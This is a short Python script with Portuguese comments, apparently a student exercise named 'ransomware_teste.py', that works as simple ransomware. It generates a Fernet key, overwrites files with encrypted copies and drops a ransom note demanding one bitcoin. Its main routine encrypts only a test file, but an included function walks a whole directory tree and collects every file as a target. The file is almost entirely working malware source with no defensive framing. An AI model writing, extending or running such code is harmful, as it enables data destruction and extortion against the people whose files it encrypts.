from cryptography.fernet import Fernet
import os


# 1. Função pra gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)


# 2. Carregar a chave criada
def carregar_chave():
    with open("chave.key", "rb") as chave_file:
        return chave_file.read()


# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)


# 4. Encontrar arquivos pra criptografar (passando um diretório, ex.: ".")
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in ("ransomware_teste.py", "LEIA ISSO.TXT") and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.TXT", "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")


# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()

    # Opção A: criptografar apenas o arquivo_de_teste.txt (se existir no diretório atual)
    alvo = "arquivo_de_teste.txt"
    if os.path.exists(alvo):
        criptografar_arquivo(alvo, chave)
        criar_mensagem_resgate()
        print("Ransomware executado! Arquivo criptografado.")
    else:
        print(f"Arquivo '{alvo}' não encontrado em: {os.getcwd()}")


if __name__ == "__main__":
    main()